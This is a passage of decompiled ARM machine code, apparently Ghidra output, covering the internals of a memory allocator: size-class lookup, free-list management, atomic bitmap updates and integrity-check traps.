  int iVar10;
  undefined4 *puVar11;
  int *piVar12;
  undefined4 *puVar13;
  uint uVar14;
  uint uVar15;
  bool bVar16;
  bool bVar17;
  undefined8 local_38;
  undefined8 uStack_30;
  undefined4 local_28;
  undefined4 uStack_24;
  
  uVar9 = param_2[5];
  uVar7 = (uVar9 << 0x14) >> 0x1a;
  if (((uVar9 & 0x20) != 0) &&
     (uVar14 = uVar9 & 0x1f,
     (param_2[3] | param_2[4]) + (1 << (param_3 & 0xff)) == (2 << uVar14) + -1)) {
    if (uVar7 < 0x30) {
      if ((uVar9 < 0x1000) || (uVar14 != 0)) {
        uVar5 = (uint)*(ushort *)(&DAT_000261e8 + uVar7 * 2) << 4;
        uVar15 = uVar5;
      }
      else {
        uVar5 = (uint)*(ushort *)(&DAT_000261e8 + uVar7 * 2) << 4;
        uVar15 = (uVar9 & 0xfffff000) - 0x10;
      }
      if ((((0xfff < uVar9 && uVar5 <= uVar15) && ((int *)param_2[1] == param_2)) &&
          (uVar7 - 7 < 0x20)) && (99 < *(byte *)((int)&DAT_000871f0 + uVar7 + 1))) {
        bVar17 = 0x11 < uVar14;
        bVar16 = uVar14 == 0x12;
        if (uVar14 < 0x13) {
          uVar9 = uVar14 * 9 + 9;
          bVar17 = *(uint *)(&DAT_00087118 + uVar7 * 4) <= uVar9;
          bVar16 = uVar9 == *(uint *)(&DAT_00087118 + uVar7 * 4);
        }
        if (bVar17 && !bVar16) goto LAB_0005bcac;
      }
    }
    piVar12 = (int *)param_2[1];
    if (piVar12 != (int *)0x0) {
      if (0x2f < uVar7) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5bbdc);
        (*pcVar1)();
      }
      piVar3 = (int *)(&DAT_00087058 + uVar7 * 4);
      piVar6 = (int *)*piVar3;
      if (piVar12 == param_2) {
        *piVar3 = 0;
      }
      else {
        iVar10 = *param_2;
        *(int **)(iVar10 + 4) = piVar12;
        piVar12 = (int *)param_2[1];
        *piVar12 = iVar10;
        if ((int *)*piVar3 == param_2) {
          *piVar3 = (int)piVar12;
        }
      }
      *param_2 = 0;
      param_2[1] = 0;
      if ((piVar6 == param_2) && (iVar10 = *piVar3, iVar10 != 0)) {
        if (*(int *)(iVar10 + 0xc) != 0) {
                    /* WARNING: Does not return */
          pcVar1 = (code *)software_udf(0,0x5bc48);
          (*pcVar1)();
        }
        bVar4 = *(byte *)(*(int *)(iVar10 + 8) + 4) & 0x1f;
        do {
          uVar7 = *(uint *)(iVar10 + 0x10);
          DataMemoryBarrier(0xb);
          while (puVar8 = (uint *)(iVar10 + 0x10), *puVar8 == uVar7) {
            bVar16 = (bool)hasExclusiveAccess(puVar8);
            if (bVar16) {
              *puVar8 = uVar7 & -(2 << bVar4);
              DataMemoryBarrier(0xb);
              *(uint *)(iVar10 + 0xc) = uVar7 & (2 << bVar4) - 1U;
              goto LAB_0005bd54;
            }
          }
          DataMemoryBarrier(0xb);
        } while( true );
      }
    }
LAB_0005bd54:
    uVar9 = param_2[5];
    uVar7 = (uVar9 << 0x14) >> 0x1a;
    if (uVar7 < 0x30) {
      *(uint *)(&DAT_00087118 + uVar7 * 4) =
           *(int *)(&DAT_00087118 + uVar7 * 4) + (~uVar9 | 0xffffffe0);
      uVar9 = param_2[5];
    }
    if (uVar9 < 0x1000) {
      iVar10 = param_2[2];
      uVar2 = FUN_0005b9d4(iVar10);
      bVar4 = *(byte *)(iVar10 + -3);
      *(undefined4 *)param_2[2] = 0;
      FUN_0005bb24(&local_38,uVar2,bVar4 & 0x1f);
      *param_1 = (int)local_38;
      param_1[1] = local_38._4_4_;
    }
    else {
      if (DAT_00087218 == -1) {
        DAT_000871d8 = 0;
        DAT_000871e0 = 0;
        DAT_000871e8 = 0;
        DAT_000871f0 = 0;
        DAT_00087218 = '\x01';
      }
      else {
        DAT_00087218 = DAT_00087218 + '\x01';
      }
      if (uVar7 - 7 < 0x20) {
        (&DAT_000871d1)[uVar7] = DAT_00087218;
      }
      uVar7 = param_2[5];
      *param_1 = param_2[2];
      param_1[1] = uVar7 & 0xfffff000;
    }
    local_38 = 0;
    uStack_30 = 0;
    local_28 = 0;
    uStack_24 = 0;
    *param_2 = 0;
    param_2[1] = 0;
    param_2[4] = 0;
    param_2[5] = 0;
    param_2[4] = 0;
    param_2[5] = 0;
    if (param_2[1] != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5be50);
      (*pcVar1)();
    }
    if (*param_2 != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5be60);
      (*pcVar1)();
    }
    if (DAT_00087038 == (int *)0x0) {
      param_2[1] = (int)param_2;
      *param_2 = (int)param_2;
      DAT_00087038 = param_2;
      return;
    }
    iVar10 = *DAT_00087038;
    param_2[1] = (int)DAT_00087038;
    *(int **)(iVar10 + 4) = param_2;
    *param_2 = iVar10;
    *(int **)param_2[1] = param_2;
    return;
  }
LAB_0005bcac:
  if ((param_2[3] | param_2[4]) == 0) {
    if (0x2f < uVar7) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5bcbc);
      (*pcVar1)();
    }
    puVar13 = (undefined4 *)(&DAT_00087058 + uVar7 * 4);
    if ((int *)*puVar13 != param_2) {
      if (param_2[1] != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5bce4);
        (*pcVar1)();
      }
      if (*param_2 != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5bcf4);
        (*pcVar1)();
      }
      puVar11 = (undefined4 *)*puVar13;
      if (puVar11 == (undefined4 *)0x0) {
        param_2[1] = (int)param_2;
        piVar12 = param_2;
      }
      else {
        piVar12 = (int *)*puVar11;
        param_2[1] = (int)puVar11;
        piVar12[1] = (int)param_2;
        puVar13 = (undefined4 *)param_2[1];
      }
      *param_2 = (int)piVar12;
      *puVar13 = param_2;
    }
  }
  DataMemoryBarrier(0xb);
  do {
    puVar8 = (uint *)(param_2 + 4);
    bVar16 = (bool)hasExclusiveAccess(puVar8);
  } while (!bVar16);
  *puVar8 = *puVar8 | 1 << (param_3 & 0xff);
  DataMemoryBarrier(0xb);
  *param_1 = 0;
  param_1[1] = 0;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005bef4 @ 0005bef4
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005c020) */
/* WARNING: Removing unreachable block (ram,0x0005c094) */
/* WARNING: Removing unreachable block (ram,0x0005c150) */
/* WARNING: Removing unreachable block (ram,0x0005c15c) */

int * FUN_0005bef4(void)

{
  uint uVar1;
  int *piVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  int local_28;
  int local_24;
  
  if (DAT_00087030 == 0) {
    iVar4 = 0;
    local_28 = (int)&local_28 * 0x41c64e6d;
    local_24 = 0;
    iVar3 = DAT_000873b0;
    do {
      if (*(int *)(iVar3 + iVar4) == 0x19) {
        FUN_00036ff0(&local_28,*(int *)(iVar3 + iVar4 + 4) + 8,8);
        iVar3 = DAT_000873b0;
      }
      else if (*(int *)(iVar3 + iVar4) == 0) goto code_r0x0005bf70;
      iVar4 = iVar4 + 8;
    } while( true );
  }
LAB_0005bf80:
  piVar2 = DAT_00087038;
  piVar5 = DAT_000873c4;
  if (DAT_000873c4 < (int *)0x1001) {
    piVar5 = (int *)0x1000;
  }
  if (DAT_00087038 != (int *)0x0) {
    if ((int *)DAT_00087038[1] == DAT_00087038) {
      DAT_00087038 = (int *)0x0;
    }
    else {
      iVar3 = *DAT_00087038;
      *(int **)(iVar3 + 4) = (int *)DAT_00087038[1];
      piVar5 = (int *)piVar2[1];
      *piVar5 = iVar3;
      if (DAT_00087038 == piVar2) {
        DAT_00087038 = piVar5;
      }
    }
    goto LAB_0005c220;
  }
  if (DAT_00087040 == 0) {
    if ((DAT_00087044 == 0) && (DAT_0008721c != -1)) {
      if (DAT_0008721c == 0) {
        software_interrupt(0);
        DAT_0008721c = 0;
        iVar3 = (int)piVar5 * 2;
        software_interrupt(0);
        FUN_0005d974(0,piVar5,0,0x32,0xffffffff);
      }
      else {
        iVar3 = DAT_0008721c + (int)piVar5;
        software_interrupt(0);
      }
      DAT_00087044 = (uint)piVar5 >> 0xc;
      piVar5 = (int *)(iVar3 - (int)piVar5);
      DAT_0008721c = iVar3;
    }
    else {
      if (DAT_00087044 == 0) {
        iVar3 = 2 << (DAT_00087048 & 0xff);
        if (0x7ffffffe < (uint)(iVar3 * (int)piVar5)) {
          iVar3 = coproc_movefrom_User_R_Thread_and_Process_ID();
          *(undefined4 *)(iVar3 + -0x5c) = 0xc;
          return (int *)0x0;
        }
        software_interrupt(0);
        DAT_00087044 = (iVar3 + -1) * ((uint)piVar5 >> 0xc);
        DAT_00087048 = DAT_00087048 + 1;
        uVar1 = (int)piVar5 - 1U & (uint)piVar5;
      }
      else {
        uVar1 = (int)piVar5 - 1U & (uint)DAT_00087054;
        piVar5 = DAT_00087054;
      }
      if (uVar1 == 0) {
        uVar1 = -(int)DAT_000873c4 & (uint)piVar5;
        software_interrupt(0);
        DAT_00087054 = piVar5;
        if (uVar1 < 0xfffff001) {
          if (uVar1 == 0) goto LAB_0005c1cc;
        }
        else {
          iVar3 = coproc_movefrom_User_R_Thread_and_Process_ID();
          *(uint *)(iVar3 + -0x5c) = -uVar1;
        }
        iVar3 = coproc_movefrom_User_R_Thread_and_Process_ID();
        if (*(int *)(iVar3 + -0x5c) != 0x26) {
          return (int *)0x0;
        }
      }
    }
LAB_0005c1cc:
    DAT_00087054 = piVar5 + 0x400;
    DAT_00087044 = DAT_00087044 - 1;
    piVar2 = piVar5;
    if (DAT_00087050 != (int *)0x0) {
      DAT_00087050[2] = (int)piVar5;
      piVar2 = DAT_0008704c;
    }
    DAT_0008704c = piVar2;
    piVar5[3] = 0xaa;
    iVar3 = DAT_0008702c;
    DAT_0008703c = piVar5 + 4;
    *piVar5 = DAT_00087028;
    piVar5[1] = iVar3;
    DAT_00087040 = 0xa9;
    DAT_00087050 = piVar5;
  }
  else {
    DAT_00087040 = DAT_00087040 + -1;
  }
  piVar2 = DAT_0008703c;
  DAT_0008703c = DAT_0008703c + 6;
LAB_0005c220:
  *piVar2 = 0;
  piVar2[1] = 0;
  return piVar2;
code_r0x0005bf70:
  DAT_00087028 = local_28;
  DAT_0008702c = local_24;
  DAT_00087030 = 1;
  goto LAB_0005bf80;
}


// ---------------------------------------------------------
// Function: FUN_0005c234 @ 0005c234
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005c630) */
/* WARNING: Removing unreachable block (ram,0x0005c2a4) */
/* WARNING: Removing unreachable block (ram,0x0005c4c0) */
/* WARNING: Removing unreachable block (ram,0x0005c554) */
/* WARNING: Removing unreachable block (ram,0x0005c4e4) */
/* WARNING: Removing unreachable block (ram,0x0005c2b0) */

longlong FUN_0005c234(undefined *param_1)

{
  code *pcVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  undefined *puVar14;
  int iVar15;
  bool bVar16;
  
  if ((undefined *)0x7fffeffe < param_1) {
    uVar8 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(uVar8 - 0x5c) = 0xc;
    return (ulonglong)uVar8 << 0x20;
  }
  if (param_1 < &UNK_0001ffec) {
    uVar8 = (uint)(param_1 + 3) >> 4;
    if ((undefined *)0x9c < param_1) {
      iVar6 = 0x7a;
      if (uVar8 < *(ushort *)(&DAT_000261e8 + (LZCOUNT(uVar8 + 1) * -4 + 0x79) * 2)) {
        iVar6 = 0x78;
      }
      uVar10 = iVar6 + LZCOUNT(uVar8 + 1) * -4;
      bVar16 = *(ushort *)(&DAT_000261e8 + uVar10 * 2) <= uVar8;
      uVar8 = uVar10;
      if (bVar16) {
        uVar8 = uVar10 | 1;
      }
    }
    if (DAT_000873ab != '\0') {
      FUN_00062e24(&DAT_00087274);
    }
    iVar6 = *(int *)(&DAT_00087058 + uVar8 * 4);
    if ((((iVar6 == 0) && (3 < (int)uVar8)) && ((int)uVar8 < 0x20)) && (uVar8 != 6)) {
      if (((uVar8 & 1) == 0) && (*(int *)(&DAT_00087118 + uVar8 * 4) == 0)) {
        iVar6 = (uVar8 | 1) * 4;
        iVar15 = *(int *)(&DAT_00087058 + iVar6);
        uVar10 = *(uint *)(&DAT_00087118 + iVar6);
        if (iVar15 == 0) {
LAB_0005c594:
          uVar10 = uVar10 + 3;
        }
        else {
          bVar16 = *(int *)(iVar15 + 0xc) == 0;
          if (bVar16) {
            iVar15 = *(int *)(iVar15 + 0x10);
          }
          if (bVar16 && iVar15 == 0) goto LAB_0005c594;
        }
        if (uVar10 < 0xd) {
          uVar8 = uVar8 | 1;
        }
        iVar6 = *(int *)(&DAT_00087058 + uVar8 * 4);
        goto LAB_0005c5a8;
      }
    }
    else {
LAB_0005c5a8:
      if (iVar6 == 0) {
        iVar6 = 0;
        uVar10 = 0;
      }
      else {
        uVar10 = *(uint *)(iVar6 + 0xc);
      }
      uVar9 = uVar10 & -uVar10;
      if (uVar9 != 0) {
        *(uint *)(iVar6 + 0xc) = uVar10 - uVar9;
        bVar3 = (byte)uVar9;
        bVar4 = (byte)(uVar9 >> 8);
        bVar5 = (byte)(uVar9 >> 0x10);
        bVar2 = (byte)(uVar9 >> 0x18);
        iVar15 = LZCOUNT((uint)(byte)((((((((bVar3 & 1) << 1 | bVar3 >> 1 & 1) << 1 | bVar3 >> 2 & 1
                                          ) << 1 | bVar3 >> 3 & 1) << 1 | bVar3 >> 4 & 1) << 1 |
                                       bVar3 >> 5 & 1) << 1 | bVar3 >> 6 & 1) << 1 | bVar3 >> 7) <<
                         0x18 | (uint)(byte)((((((((bVar4 & 1) << 1 | bVar4 >> 1 & 1) << 1 |
                                                 bVar4 >> 2 & 1) << 1 | bVar4 >> 3 & 1) << 1 |
                                               bVar4 >> 4 & 1) << 1 | bVar4 >> 5 & 1) << 1 |
                                             bVar4 >> 6 & 1) << 1 | bVar4 >> 7) << 0x10 |
                         (uint)(byte)((((((((bVar5 & 1) << 1 | bVar5 >> 1 & 1) << 1 | bVar5 >> 2 & 1
                                          ) << 1 | bVar5 >> 3 & 1) << 1 | bVar5 >> 4 & 1) << 1 |
                                       bVar5 >> 5 & 1) << 1 | bVar5 >> 6 & 1) << 1 | bVar5 >> 7) <<
                         8 | (uint)(byte)((((((((bVar2 & 1) << 1 | bVar2 >> 1 & 1) << 1 |
                                              bVar2 >> 2 & 1) << 1 | bVar2 >> 3 & 1) << 1 |
                                            bVar2 >> 4 & 1) << 1 | bVar2 >> 5 & 1) << 1 |
                                          bVar2 >> 6 & 1) << 1 | bVar2 >> 7));
        goto LAB_0005c5d4;
      }
    }
    iVar15 = FUN_0005c760(uVar8,param_1);
    if (iVar15 == -1 || iVar15 + 1 < 0 != SCARRY4(iVar15,1)) {
      iVar7 = 0;
      if (DAT_00087274 != 0xffffffff && (int)(DAT_00087274 + 1) < 0 == SCARRY4(DAT_00087274,1)) {
        return 0x8723800000000;
      }
      DataMemoryBarrier(0xb);
      do {
        uVar8 = DAT_00087274 + 0x7fffffff;
        bVar16 = (bool)hasExclusiveAccess(0x87274);
      } while (!bVar16);
      bVar16 = DAT_00087274 != 0x80000001;
      DataMemoryBarrier(0xb);
      uVar10 = DAT_00087274;
      DAT_00087274 = uVar8;
      if (bVar16) {
        puVar14 = (undefined *)0x81;
        software_interrupt(0);
LAB_0005c560:
        return ZEXT48(puVar14) << 0x20;
      }
      goto LAB_0005c75c;
    }
    iVar6 = *(int *)(&DAT_00087058 + uVar8 * 4);
  }
  else {
    puVar14 = param_1 + 0x14;
    software_interrupt(0);
    if (DAT_000873ab != '\0') {
      FUN_00062e24(&DAT_00087274,puVar14,3,0x22);
    }
    if (DAT_00087218 == -1) {
      DAT_000871d8 = 0;
      DAT_000871e0 = 0;
      DAT_000871e8 = 0;
      DAT_000871f0 = 0;
      DAT_00087218 = '\x01';
      iVar6 = FUN_0005bef4();
    }
    else {
      DAT_00087218 = DAT_00087218 + '\x01';
      iVar6 = FUN_0005bef4();
    }
    if (iVar6 == 0) {
      if (DAT_00087274 == 0xffffffff || (int)(DAT_00087274 + 1) < 0 != SCARRY4(DAT_00087274,1)) {
        DataMemoryBarrier(0xb);
        do {
          uVar8 = DAT_00087274 + 0x7fffffff;
          bVar16 = (bool)hasExclusiveAccess(0x87274);
        } while (!bVar16);
        bVar16 = DAT_00087274 != 0x80000001;
        DataMemoryBarrier(0xb);
        DAT_00087274 = uVar8;
        if (bVar16) {
          software_interrupt(0);
        }
      }
      software_interrupt(0);
      goto LAB_0005c560;
    }
    iVar15 = 0;
    *(undefined4 *)(iVar6 + 8) = 0;
    *(undefined4 *)(iVar6 + 0x10) = 0;
    iRam00000000 = iVar6;
    *(undefined4 *)(iVar6 + 0xc) = 0;
    *(uint *)(iVar6 + 0x14) = (uint)(param_1 + 0x1013) & 0xfffff000 | 0xfe0;
    DAT_00087034 = DAT_00087034 + 1;
  }
LAB_0005c5d4:
  uVar8 = DAT_00087034 & 0xff;
  if (DAT_00087274 == 0xffffffff || (int)(DAT_00087274 + 1) < 0 != SCARRY4(DAT_00087274,1)) {
    DataMemoryBarrier(0xb);
    do {
      uVar10 = DAT_00087274 + 0x7fffffff;
      bVar16 = (bool)hasExclusiveAccess(0x87274);
    } while (!bVar16);
    bVar16 = DAT_00087274 != 0x80000001;
    DataMemoryBarrier(0xb);
    DAT_00087274 = uVar10;
    if (bVar16) {
      software_interrupt(0);
    }
  }
  uVar10 = *(uint *)(iVar6 + 0x14);
  if ((uVar10 < 0x1000) || ((uVar10 & 0x1f) != 0)) {
    iVar11 = (uint)*(ushort *)(&DAT_000261e8 + ((uVar10 << 0x14) >> 0x1a) * 2) << 4;
  }
  else {
    iVar11 = (uVar10 & 0xfffff000) - 0x10;
  }
  iVar13 = iVar11 * iVar15 + *(int *)(iVar6 + 8);
  uVar10 = (iVar11 - (int)param_1) - 4;
  iVar12 = iVar13 + 0x10;
  if (*(char *)(iVar13 + 0xd) != '\0') {
    uVar8 = *(ushort *)(iVar13 + 0xe) + 1;
  }
  uVar9 = uVar10 >> 4;
  uVar8 = uVar8 & 0xff;
  if (*(char *)(iVar13 + 0xc) != '\0') {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c6ac);
    (*pcVar1)();
  }
  if (uVar9 < uVar8) {
    uVar10 = uVar9 | uVar10 >> 5;
    uVar10 = uVar10 | uVar10 >> 2;
    uVar8 = uVar8 & (uVar10 | uVar10 >> 4);
    if (uVar9 < uVar8) {
      uVar8 = uVar8 + ~uVar9;
    }
    if (uVar9 < uVar8) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c6dc);
      (*pcVar1)();
    }
  }
  iVar7 = iVar12;
  if (uVar8 != 0) {
    *(undefined1 *)(iVar13 + 0xd) = 0xe0;
    iVar7 = iVar12 + uVar8 * 0x10;
    *(short *)(iVar13 + 0xe) = (short)uVar8;
  }
  iVar12 = iVar12 + iVar11;
  if (uVar8 != 0) {
    *(undefined1 *)(iVar7 + -4) = 0;
  }
  iVar6 = *(int *)(iVar6 + 8);
  *(char *)(iVar7 + -3) = (char)iVar15;
  *(short *)(iVar7 + -2) = (short)((iVar7 - iVar6) - 0x10U >> 4);
  iVar6 = (iVar12 + -4) - (int)(param_1 + iVar7);
  if (iVar6 == 0) {
    iVar6 = 0;
  }
  else {
    *(undefined1 *)((iVar12 + -4) - iVar6) = 0;
    if (4 < iVar6) {
      *(int *)(iVar12 + -8) = iVar6;
      iVar6 = 5;
      *(undefined1 *)(iVar12 + -9) = 0;
    }
  }
  uVar10 = *(byte *)(iVar7 + -3) & 0x1f | iVar6 << 5;
  *(char *)(iVar7 + -3) = (char)uVar10;
LAB_0005c75c:
  return CONCAT44(uVar10,iVar7);
}


// ---------------------------------------------------------
// Function: FUN_0005c760 @ 0005c760
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005cf20) */
/* WARNING: Removing unreachable block (ram,0x0005cf30) */

int FUN_0005c760(uint param_1,int param_2)

{
  code *pcVar1;
  char cVar2;
  ushort uVar3;
  byte bVar4;
  byte bVar5;
  bool bVar6;
  byte bVar7;
  int *piVar8;
  uint *puVar9;
  byte bVar10;
  uint uVar11;
  int *piVar12;
  int iVar13;
  uint uVar14;
  byte *pbVar15;
  int iVar16;
  undefined4 *puVar17;
  uint uVar18;
  int iVar19;
  char *pcVar20;
  undefined4 *puVar21;
  uint uVar22;
  undefined4 *puVar23;
  uint uVar24;
  int iVar25;
  uint uVar26;
  int iVar27;
  bool bVar28;
  bool bVar29;
  bool bVar30;
  bool bVar31;
  
  iVar19 = param_1 * 4;
  puVar23 = (undefined4 *)(&DAT_00087058 + iVar19);
  piVar8 = (int *)*puVar23;
  if (piVar8 != (int *)0x0) {
    uVar11 = piVar8[3];
    if (uVar11 == 0) {
      piVar12 = (int *)piVar8[1];
      if (piVar8[4] == 0) {
        if (piVar12 == piVar8) {
          *puVar23 = 0;
        }
        else {
          iVar13 = *piVar8;
          *(int **)(iVar13 + 4) = piVar12;
          piVar12 = (int *)piVar8[1];
          *piVar12 = iVar13;
          if ((int *)*puVar23 == piVar8) {
            *puVar23 = piVar12;
          }
        }
        *piVar8 = 0;
        piVar8[1] = 0;
        piVar12 = (int *)*puVar23;
        if (piVar12 == (int *)0x0) goto LAB_0005c90c;
      }
      else {
        *puVar23 = piVar12;
      }
      uVar11 = piVar12[4];
      if (((piVar12[5] & 0x20U) != 0) && (uVar11 == (2 << (piVar12[5] & 0x1fU)) - 1U)) {
        piVar12 = (int *)piVar12[1];
        uVar11 = piVar12[4];
        *puVar23 = piVar12;
      }
      bVar10 = *(byte *)(piVar12[2] + 4);
      uVar22 = bVar10 & 0x1f;
      if (((2 << uVar22) - 1U & uVar11) == 0) {
        piVar8 = (int *)piVar12[1];
        if (piVar8 != piVar12) {
          *puVar23 = piVar8;
          iVar13 = piVar8[3];
          goto joined_r0x0005cba4;
        }
        iVar27 = 0;
        iVar13 = (uint)*(ushort *)(&DAT_000261e8 + ((uint)(piVar12[5] << 0x14) >> 0x1a) * 2) * 0x10;
        uVar11 = uVar22 + 1;
        do {
          uVar14 = iVar13 * (uVar22 + 2) + 0x10 + iVar27;
          uVar24 = ((uVar22 * 0x10 + 0x30) *
                    (uint)*(ushort *)(&DAT_000261e8 + ((uint)(piVar12[5] << 0x14) >> 0x1a) * 2) |
                   0xf) + iVar27;
          iVar27 = iVar27 + iVar13;
          uVar11 = uVar11 + 1;
        } while ((int)(uVar24 ^ uVar14) < 0x1000);
        uVar22 = (piVar12[5] & 0x1fU) + 1;
        if (uVar11 < uVar22) {
          uVar22 = uVar11;
        }
        *(byte *)(piVar12[2] + 4) = (char)uVar22 - 1U & 0x1f | bVar10 & 0xe0;
      }
      iVar13 = piVar12[3];
      piVar8 = piVar12;
joined_r0x0005cba4:
      if (iVar13 != 0) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5c854);
        (*pcVar1)();
      }
      bVar10 = *(byte *)(piVar8[2] + 4) & 0x1f;
      do {
        uVar11 = piVar8[4];
        DataMemoryBarrier(0xb);
        while (puVar9 = (uint *)(piVar8 + 4), *puVar9 == uVar11) {
          bVar30 = (bool)hasExclusiveAccess(puVar9);
          if (bVar30) {
            *puVar9 = uVar11 & -(2 << bVar10);
            DataMemoryBarrier(0xb);
            uVar11 = uVar11 & (2 << bVar10) - 1U;
            piVar8[3] = uVar11;
            if (uVar11 == 0) {
                    /* WARNING: Does not return */
              pcVar1 = (code *)software_udf(0,0x5c8b8);
              (*pcVar1)();
            }
            uVar22 = (uint)(piVar8[5] << 0x14) >> 0x1a;
            if (uVar22 - 7 < 0x20) {
              pcVar20 = (char *)((int)&DAT_000871f0 + uVar22 + 1);
              cVar2 = *pcVar20;
              if (cVar2 != '\0') {
                *pcVar20 = cVar2 + -1;
              }
            }
            goto LAB_0005c8e8;
          }
        }
        DataMemoryBarrier(0xb);
      } while( true );
    }
LAB_0005c8e8:
    uVar22 = uVar11 & -uVar11;
    piVar8[3] = uVar11 - uVar22;
    if (uVar22 != 0) {
      bVar7 = (byte)uVar22;
      bVar4 = (byte)(uVar22 >> 8);
      bVar5 = (byte)(uVar22 >> 0x10);
      bVar10 = (byte)(uVar22 >> 0x18);
      return LZCOUNT((uint)(byte)((((((((bVar7 & 1) << 1 | bVar7 >> 1 & 1) << 1 | bVar7 >> 2 & 1) <<
                                      1 | bVar7 >> 3 & 1) << 1 | bVar7 >> 4 & 1) << 1 |
                                   bVar7 >> 5 & 1) << 1 | bVar7 >> 6 & 1) << 1 | bVar7 >> 7) << 0x18
                     | (uint)(byte)((((((((bVar4 & 1) << 1 | bVar4 >> 1 & 1) << 1 | bVar4 >> 2 & 1)
                                        << 1 | bVar4 >> 3 & 1) << 1 | bVar4 >> 4 & 1) << 1 |
                                     bVar4 >> 5 & 1) << 1 | bVar4 >> 6 & 1) << 1 | bVar4 >> 7) <<
                       0x10 | (uint)(byte)((((((((bVar5 & 1) << 1 | bVar5 >> 1 & 1) << 1 |
                                               bVar5 >> 2 & 1) << 1 | bVar5 >> 3 & 1) << 1 |
                                             bVar5 >> 4 & 1) << 1 | bVar5 >> 5 & 1) << 1 |
                                           bVar5 >> 6 & 1) << 1 | bVar5 >> 7) << 8 |
                     (uint)(byte)((((((((bVar10 & 1) << 1 | bVar10 >> 1 & 1) << 1 | bVar10 >> 2 & 1)
                                      << 1 | bVar10 >> 3 & 1) << 1 | bVar10 >> 4 & 1) << 1 |
                                   bVar10 >> 5 & 1) << 1 | bVar10 >> 6 & 1) << 1 | bVar10 >> 7));
    }
  }
LAB_0005c90c:
  uVar3 = *(ushort *)(&DAT_000261e8 + param_1 * 2);
  piVar8 = (int *)FUN_0005bef4();
  uVar11 = DAT_000873c4;
  if (piVar8 == (int *)0x0) {
    return -1;
  }
  iVar13 = (uint)uVar3 * 0x10;
  puVar9 = (uint *)(&DAT_00087118 + iVar19);
  uVar22 = *puVar9;
  if ((int)param_1 < 9) {
    iVar27 = param_1 * 3;
    uVar14 = (uint)(byte)(&DAT_000261cc)[iVar27];
    if ((uVar22 < uVar14 << 2) &&
       (uVar14 = (uint)(byte)(&DAT_000261cd)[iVar27], uVar22 < uVar14 << 2)) {
      uVar14 = (uint)(byte)(&DAT_000261ce)[iVar27];
    }
  }
  else {
    uVar14 = (uint)(byte)(&DAT_00015fd6)[param_1 & 3];
    do {
      uVar24 = uVar14;
      if ((uVar14 & 1) != 0) break;
      uVar26 = uVar14 * 4;
      uVar14 = uVar14 >> 1;
    } while (uVar22 < uVar26);
    do {
      uVar14 = uVar24;
      uVar24 = uVar14 >> 1;
    } while (uVar14 * iVar13 >> 0x14 != 0);
  }
  uVar24 = 2;
  if (DAT_000873c4 >> 1 < iVar13 + 0x10U) {
    uVar24 = 1;
  }
  if (uVar14 != 1) {
    uVar24 = uVar14;
  }
  uVar26 = uVar24 * iVar13;
  uVar14 = uVar24;
  if (uVar26 + 0x10 <= DAT_000873c4 >> 1) {
    uVar11 = uVar26 >> 4;
    if (uVar26 < 0xa0) {
      iVar19 = FUN_0005c760(uVar11,uVar26 | 0xc);
      uVar22 = uVar11;
      if (iVar19 == -1 || iVar19 + 1 < 0 != SCARRY4(iVar19,1)) {
LAB_0005ca98:
        *piVar8 = 0;
        piVar8[1] = 0;
        piVar8[4] = 0;
        piVar8[5] = 0;
        piVar8[4] = 0;
        piVar8[5] = 0;
        if (piVar8[1] != 0) {
                    /* WARNING: Does not return */
          pcVar1 = (code *)software_udf(0,0x5cacc);
          (*pcVar1)();
        }
        if (*piVar8 != 0) {
                    /* WARNING: Does not return */
          pcVar1 = (code *)software_udf(0,0x5cae0);
          (*pcVar1)();
        }
        if (DAT_00087038 == (int *)0x0) {
          piVar8[1] = (int)piVar8;
          goto LAB_0005cfbc;
        }
        goto LAB_0005cf94;
      }
    }
    else {
      iVar19 = 0x7a;
      if (uVar11 < *(ushort *)(&DAT_000261e8 + (LZCOUNT(uVar11 + 1) * -4 + 0x79) * 2)) {
        iVar19 = 0x78;
      }
      uVar22 = iVar19 + LZCOUNT(uVar11 + 1) * -4;
      if (*(ushort *)(&DAT_000261e8 + uVar22 * 2) <= uVar11) {
        uVar22 = uVar22 | 1;
      }
      iVar19 = FUN_0005c760(uVar22,uVar26 | 0xc);
      if (iVar19 == -1 || iVar19 + 1 < 0 != SCARRY4(iVar19,1)) goto LAB_0005ca98;
    }
    iVar27 = *(int *)(&DAT_00087058 + uVar22 * 4);
    uVar26 = DAT_00087034 & 0xff;
    uVar3 = *(ushort *)(&DAT_000261e8 + uVar22 * 2);
    uVar11 = *(uint *)(iVar27 + 0x14);
    if ((uVar11 < 0x1000) || ((uVar11 & 0x1f) != 0)) {
      iVar25 = (uint)*(ushort *)(&DAT_000261e8 + ((uVar11 << 0x14) >> 0x1a) * 2) << 4;
    }
    else {
      iVar25 = (uVar11 & 0xfffff000) - 0x10;
    }
    iVar16 = iVar25 * iVar19 + *(int *)(iVar27 + 8);
    uVar11 = (iVar25 - ((uint)uVar3 * 0x10 + -4)) - 4;
    puVar17 = (undefined4 *)(iVar16 + 0x10);
    if (*(char *)(iVar16 + 0xd) != '\0') {
      uVar26 = *(ushort *)(iVar16 + 0xe) + 1;
    }
    uVar22 = uVar11 >> 4;
    uVar26 = uVar26 & 0xff;
    if (*(char *)(iVar16 + 0xc) != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5cbf4);
      (*pcVar1)();
    }
    if (uVar22 < uVar26) {
